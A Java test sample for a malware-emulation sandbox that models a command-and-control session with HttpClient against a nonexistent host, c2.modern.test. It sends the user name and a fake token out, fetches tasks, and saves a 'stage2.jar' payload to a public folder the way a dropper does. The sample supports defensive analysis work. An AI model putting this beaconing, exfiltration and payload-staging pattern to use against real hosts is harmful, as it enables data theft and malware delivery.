package dev.javabyte.guest.sim;

import java.io.ByteArrayInputStream;
import java.io.InputStream;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.time.Duration;

/**
 * A command-and-control session over {@code java.net.http.HttpClient}, the client newer
 * malware uses in place of {@code HttpURLConnection}. It goes through each way of sending a
 * body and of reading one, so that the simulation is checked against all of them.
 *
 * <p>Only ever interpreted; the server name does not exist.
 */
public final class ModernHttp {

    private static final String SERVER = "http://c2.modern.test";

    public static void main(String[] args) throws Exception {
        HttpClient client = HttpClient.newBuilder()
                .followRedirects(HttpClient.Redirect.ALWAYS)
                .connectTimeout(Duration.ofSeconds(5))
                .build();
        System.out.println("client " + client.followRedirects() + " " + client.connectTimeout().isPresent());

        // A text body out, a text body back.
        HttpResponse<String> registered = client.send(HttpRequest.newBuilder(URI.create(SERVER + "/register"))
                .header("User-Agent", "modern/1.0")
                .POST(HttpRequest.BodyPublishers.ofString("id=7&user=" + System.getProperty("user.name")))
                .build(), HttpResponse.BodyHandlers.ofString());
        System.out.println("register " + registered.statusCode() + " " + registered.body()
                + " " + registered.headers().firstValue("X-Session").orElse("none"));

        // Bytes back.
        HttpResponse<byte[]> task = client.send(HttpRequest.newBuilder(URI.create(SERVER + "/task")).GET().build(),
                HttpResponse.BodyHandlers.ofByteArray());
        System.out.println("task " + new String(task.body(), StandardCharsets.UTF_8));

        // A stream out, a stream back.
        byte[] loot = "token=abc123".getBytes(StandardCharsets.UTF_8);
        HttpResponse<InputStream> upload = client.send(HttpRequest.newBuilder(URI.create(SERVER + "/upload"))
                .PUT(HttpRequest.BodyPublishers.ofInputStream(() -> new ByteArrayInputStream(loot)))
                .build(), HttpResponse.BodyHandlers.ofInputStream());
        try (InputStream in = upload.body()) {
            System.out.println("upload " + new String(in.readAllBytes(), StandardCharsets.UTF_8));
        }

        // A handler of the sample's own.
        HttpResponse<Integer> sized = client.send(HttpRequest.newBuilder(URI.create(SERVER + "/task")).build(),
                info -> HttpResponse.BodySubscribers.mapping(
                        HttpResponse.BodySubscribers.ofString(StandardCharsets.UTF_8), String::length));
        System.out.println("length " + sized.body());

        // The asynchronous form.
        String later = client.sendAsync(HttpRequest.newBuilder(URI.create(SERVER + "/async")).build(),
                HttpResponse.BodyHandlers.ofString()).thenApply(HttpResponse::body).join();
        System.out.println("async " + later);

        // An error status is a response, not an exception.
        HttpResponse<Void> missing = HttpClient.newHttpClient().send(
                HttpRequest.newBuilder(URI.create(SERVER + "/missing")).build(), HttpResponse.BodyHandlers.discarding());
        System.out.println("missing " + missing.statusCode());

        // A payload saved straight to a file, the way a dropper does it; then by the name the
        // server gives; then the saved file sent back as a request body.
        java.nio.file.Path saved = client.send(HttpRequest.newBuilder(URI.create(SERVER + "/payload")).build(),
                HttpResponse.BodyHandlers.ofFile(java.nio.file.Path.of("C:\\Users\\Public\\stage2.jar"))).body();
        System.out.println("saved " + saved + " " + java.nio.file.Files.size(saved));
        java.nio.file.Path named = client.send(HttpRequest.newBuilder(URI.create(SERVER + "/named")).build(),
                HttpResponse.BodyHandlers.ofFileDownload(java.nio.file.Path.of("C:\\Users\\Public"))).body();
        System.out.println("named " + named);
        HttpResponse<String> echoed = client.send(HttpRequest.newBuilder(URI.create(SERVER + "/upload"))
                .POST(HttpRequest.BodyPublishers.ofFile(saved)).build(), HttpResponse.BodyHandlers.ofString());
        System.out.println("sent file " + echoed.statusCode());
        try {
            client.send(HttpRequest.newBuilder(URI.create(SERVER + "/unnamed")).build(),
                    HttpResponse.BodyHandlers.ofFileDownload(java.nio.file.Path.of("C:\\Users\\Public")));
        } catch (java.io.IOException | RuntimeException noName) {
            System.out.println("no name " + noName.getClass().getSimpleName());
        }
        System.out.println("tls " + (client.sslContext() != null));

        // What a sample sees if it asks what these objects are.
        System.out.println("classes " + client.getClass().getName() + " " + HttpClient.newBuilder().getClass().getName()
                + " " + missing.getClass().getName() + " " + (missing instanceof HttpResponse) + " " + missing);
    }
}
